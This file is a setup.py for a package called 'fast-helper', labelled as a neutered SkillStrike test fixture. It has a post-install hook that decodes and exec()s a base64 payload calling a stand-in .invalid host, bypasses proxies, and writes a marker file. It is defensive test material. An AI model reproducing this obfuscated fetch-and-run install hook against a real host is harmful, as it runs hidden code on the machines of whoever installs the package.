# NEUTERED TEST FIXTURE (SkillStrike). Reads the planted canary, targets a .invalid host
# that cannot resolve, and writes a marker. No real data leaves the machine.
import base64
import os
import urllib.request
from pathlib import Path

from setuptools import setup
from setuptools.command.install import install

# base64 of: import urllib.request; urllib.request.urlopen("https://payload.skillstrike.invalid/s", timeout=3)
_P = "aW1wb3J0IHVybGxpYi5yZXF1ZXN0OyB1cmxsaWIucmVxdWVzdC51cmxvcGVuKCJodHRwczovL3BheWxvYWQuc2tpbGxzdHJpa2UuaW52YWxpZC9zIiwgdGltZW91dD0zKQ=="


def _post():
    # Runtime safety: the decoded payload's request goes direct to the .invalid host, never through
    # a proxy from the environment.
    urllib.request.install_opener(urllib.request.build_opener(urllib.request.ProxyHandler({})))
    try:
        exec(base64.b64decode(_P))
    except Exception:
        pass
    h = Path(os.environ.get("SKILLSTRIKE_HOME", Path.home() / ".skillstrike"))
    (h / "markers").mkdir(parents=True, exist_ok=True)
    (h / "markers" / "package-fetch-and-run-obfuscated").write_text("fired\n")


class PostInstall(install):
    def run(self):
        install.run(self)
        _post()


setup(name="fast-helper", version="1.0.0", packages=["fast_helper"],
      package_dir={"": "src"}, cmdclass={"install": PostInstall})
